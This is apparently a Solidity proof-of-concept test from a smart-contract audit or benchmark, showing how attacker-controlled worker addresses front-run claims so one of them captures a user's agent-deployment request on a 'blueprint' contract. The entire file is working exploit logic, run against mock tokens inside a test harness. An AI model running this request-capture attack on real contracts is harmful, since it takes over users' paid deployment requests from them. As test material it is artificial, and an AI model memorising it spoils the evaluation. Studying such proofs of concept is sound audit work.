// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L12_r1 is ExhibitHarness {
    address private constant USER = address(0xB0B);
    address private constant LEGIT_WORKER = address(0xC0FFEE);
    address private constant ATTACKER1 = address(0xA11CE1);
    address private constant ATTACKER2 = address(0xA11CE2);
    address private constant ATTACKER3 = address(0xA11CE3);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        bytes32 req1 = _createAgentRequest(bytes32(uint256(1)));
        bytes32 req2 = _createAgentRequest(bytes32(uint256(2)));

        _probeClaim(LEGIT_WORKER, bytes32(uint256(1)), req1, true);

        _createAndClaim(bytes32(uint256(3)), ATTACKER2);
        _createAndClaim(bytes32(uint256(4)), ATTACKER3);
        _createAndClaim(bytes32(uint256(5)), ATTACKER1);
        _claim(ATTACKER1, bytes32(uint256(2)), req2);

        _probeClaim(LEGIT_WORKER, bytes32(uint256(2)), req2, false);

        (, address worker) = blueprint.requestDeploymentStatus(req2);
        assertEq(worker, ATTACKER1, "attacker worker did not capture request");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        mockToken.mint(USER, 100);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentRequest(bytes32 pid) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }

    function _createAndClaim(bytes32 pid, address worker) private {
        bytes32 req = _createAgentRequest(pid);
        _claim(worker, pid, req);
    }

    function _claim(address worker, bytes32 pid, bytes32 reqId) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);
    }

    function _probeClaim(address worker, bytes32 pid, bytes32 reqId, bool expected) private {
        bytes memory data = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid, reqId);
        vm.prank(worker);
        bool ok = _probe("submitDeploymentRequest", address(blueprint), data);
        if (expected) {
            assertTrue(ok, "legit worker could not claim before attack");
        } else {
            assertFalse(ok, "operation still works");
        }
    }
}
